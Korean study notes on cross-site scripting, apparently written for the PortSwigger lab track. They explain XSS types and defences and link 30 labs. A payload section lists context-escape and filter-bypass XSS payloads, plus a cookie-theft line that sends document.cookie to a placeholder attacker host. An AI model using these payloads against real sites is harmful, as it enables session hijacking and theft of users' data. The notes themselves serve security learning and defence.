# 크로스 사이트 스크립팅 (XSS)

- 원문 주제: Cross-site scripting
- 공식 랩 목록: [LABS.md](../../LABS.md#xss)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

공격자가 넣은 스크립트가 **다른 사용자의 브라우저에서 실행**되는 취약점. 피해자의 세션으로 동작하므로 쿠키 탈취, 요청 위조, 화면 변조가 가능하다.

종류:

| 종류 | 페이로드가 저장되는 곳 | 실행 시점 |
|---|---|---|
| **Reflected** | 저장 안 됨. 요청에 실어 보낸 값이 그 응답에 그대로 반사 | 피해자가 악성 링크를 클릭할 때 |
| **Stored** | 서버(DB, 게시글, 댓글 등)에 저장 | 저장된 페이지를 보는 모든 사용자 |
| **DOM-based** | 서버를 거치지 않고 클라이언트 JS가 직접 처리 | `location.*` 같은 source가 위험한 sink로 흘러갈 때 |

핵심은 **입력이 삽입되는 컨텍스트**다. HTML 본문, 속성값, JS 문자열, URL 등 어디에 들어가느냐에 따라 탈출 방법(페이로드)이 달라진다.

## 공격 흐름 / 체크리스트

1. 입력값이 응답/DOM의 어디에 나타나는지 찾는다(반사 지점).
2. 그 지점의 **컨텍스트**를 파악한다. HTML 본문인가, 속성 안인가, `<script>` 안인가.
3. 컨텍스트를 탈출할 특수문자(`<`, `>`, `"`, `'`)가 인코딩 없이 통과하는지 본다.
4. 통과하면 해당 컨텍스트에 맞는 페이로드를 만든다.
5. 필터가 있으면 허용된 태그/이벤트, 대체 벡터(SVG, 커스텀 요소), 인코딩으로 우회한다.
6. 실제 공격 시나리오(쿠키 탈취, CSRF 토큰 탈취 등)로 연결한다.

## 자주 쓰는 페이로드

```text
# HTML 본문
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

# 속성값 탈출 (예: value="여기")
"><script>alert(1)</script>
" autofocus onfocus=alert(1) x="

# JS 문자열 탈출 (예: var x='여기')
'-alert(1)-'
';alert(1)//

# 태그 대부분 차단 시 (커스텀 요소)
<xss id=x onfocus=alert(1) tabindex=1>  (hash로 포커스 유발: #x)

# 쿠키 탈취 (실제 공격)
<script>fetch('https://ATTACKER/?c='+document.cookie)</script>
```

## 방어 방법

- 출력 시 **컨텍스트에 맞는 인코딩**을 적용한다(HTML 엔티티, 속성, JS, URL 각각 다름).
- 프레임워크의 자동 이스케이프를 끄지 않는다(React `dangerouslySetInnerHTML`, Angular `bypassSecurityTrust*` 주의).
- HTML을 꼭 허용해야 하면 DOMPurify 같은 검증된 새니타이저를 쓴다.
- **CSP**로 인라인 스크립트와 외부 출처를 제한해 공격 영향을 줄인다(보조 방어).
- 쿠키에 `HttpOnly`를 붙여 JS의 쿠키 접근을 막는다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [아무것도 인코딩되지 않은 HTML 컨텍스트의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded) |[풀이](01-html-context-nothing-encoded.md) |
| ⬜ | 🟢 초급 | [아무것도 인코딩되지 않은 HTML 컨텍스트의 Stored XSS](https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded) |[풀이](02-html-context-nothing-encoded.md) |
| ⬜ | 🟢 초급 | [source가 location.search이고 sink가 document.write인 DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink) |[풀이](03-document-write-sink.md) |
| ⬜ | 🟢 초급 | [source가 location.search이고 sink가 innerHTML인 DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink) |[풀이](04-innerhtml-sink.md) |
| ⬜ | 🟢 초급 | [location.search source와 jQuery 앵커 href 속성 sink의 DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink) |[풀이](05-jquery-href-attribute-sink.md) |
| ⬜ | 🟢 초급 | [hashchange 이벤트와 jQuery 셀렉터 sink의 DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event) |[풀이](06-jquery-selector-hash-change-event.md) |
| ⬜ | 🟢 초급 | [꺾쇠괄호가 HTML 인코딩된 속성 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded) |[풀이](07-attribute-angle-brackets-html-encoded.md) |
| ⬜ | 🟢 초급 | [큰따옴표가 HTML 인코딩된 앵커 href 속성 안의 Stored XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded) |[풀이](08-href-attribute-double-quotes-html-encoded.md) |
| ⬜ | 🟢 초급 | [꺾쇠괄호가 HTML 인코딩된 JavaScript 문자열 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded) |[풀이](09-javascript-string-angle-brackets-html-encoded.md) |
| ⬜ | 🟡 중급 | [select 요소 안에서 location.search source와 document.write sink를 쓰는 DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element) |[풀이](10-document-write-sink-inside-select-element.md) |
| ⬜ | 🟡 중급 | [꺾쇠괄호와 큰따옴표가 HTML 인코딩된 AngularJS 표현식의 DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression) |[풀이](11-angularjs-expression.md) |
| ⬜ | 🟡 중급 | [Reflected DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected) |[풀이](12-dom-xss-reflected.md) |
| ⬜ | 🟡 중급 | [Stored DOM XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored) |[풀이](13-dom-xss-stored.md) |
| ⬜ | 🟡 중급 | [대부분의 태그와 속성이 차단된 HTML 컨텍스트의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked) |[풀이](14-html-context-with-most-tags-and-attributes-blocked.md) |
| ⬜ | 🟡 중급 | [커스텀 태그 외 모든 태그가 차단된 HTML 컨텍스트의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked) |[풀이](15-html-context-with-all-standard-tags-blocked.md) |
| ⬜ | 🟡 중급 | [일부 SVG 마크업이 허용된 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed) |[풀이](16-some-svg-markup-allowed.md) |
| ⬜ | 🟡 중급 | [canonical link 태그 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag) |[풀이](17-canonical-link-tag.md) |
| ⬜ | 🟡 중급 | [작은따옴표와 백슬래시가 이스케이프된 JavaScript 문자열 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-single-quote-backslash-escaped) |[풀이](18-javascript-string-single-quote-backslash-escaped.md) |
| ⬜ | 🟡 중급 | [꺾쇠괄호·큰따옴표는 HTML 인코딩, 작은따옴표는 이스케이프된 JavaScript 문자열 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped) |[풀이](19-javascript-string-angle-brackets-double-quotes-encoded-singl.md) |
| ⬜ | 🟡 중급 | [꺾쇠괄호·큰따옴표는 HTML 인코딩, 작은따옴표·백슬래시는 이스케이프된 onclick 이벤트 안의 Stored XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-html-encoded-single-quotes-backslash-escaped) |[풀이](20-onclick-event-angle-brackets-double-quotes-html-encoded-sing.md) |
| ⬜ | 🟡 중급 | [꺾쇠괄호·따옴표·백슬래시·백틱이 유니코드 이스케이프된 템플릿 리터럴 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-template-literal-angle-brackets-single-double-quotes-backslash-backticks-escaped) |[풀이](21-javascript-template-literal-angle-brackets-single-double-quo.md) |
| ⬜ | 🟡 중급 | [XSS로 쿠키 탈취하기](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies) |[풀이](22-stealing-cookies.md) |
| ⬜ | 🟡 중급 | [XSS로 비밀번호 가로채기](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords) |[풀이](23-capturing-passwords.md) |
| ⬜ | 🟡 중급 | [XSS로 CSRF 방어 우회하기](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf) |[풀이](24-perform-csrf.md) |
| ⬜ | 🔴 고급 | [문자열 없이 AngularJS 샌드박스를 탈출하는 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings) |[풀이](25-angular-sandbox-escape-without-strings.md) |
| ⬜ | 🔴 고급 | [AngularJS 샌드박스 탈출과 CSP가 있는 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp) |[풀이](26-angular-sandbox-escape-and-csp.md) |
| ⬜ | 🔴 고급 | [이벤트 핸들러와 href 속성이 차단된 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked) |[풀이](27-event-handlers-and-href-attributes-blocked.md) |
| ⬜ | 🔴 고급 | [일부 문자가 차단된 JavaScript URL 안의 Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-url-some-characters-blocked) |[풀이](28-javascript-url-some-characters-blocked.md) |
| ⬜ | 🟡 중급 | [매우 엄격한 CSP로 보호된 Reflected XSS: dangling markup 공격](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack) |[풀이](29-very-strict-csp-with-dangling-markup-attack.md) |
| ⬜ | 🔴 고급 | [CSP로 보호된 Reflected XSS: CSP 우회](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass) |[풀이](30-csp-bypass.md) |

## 참고

- [PortSwigger — Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting)
- [PortSwigger — XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- [OWASP — XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
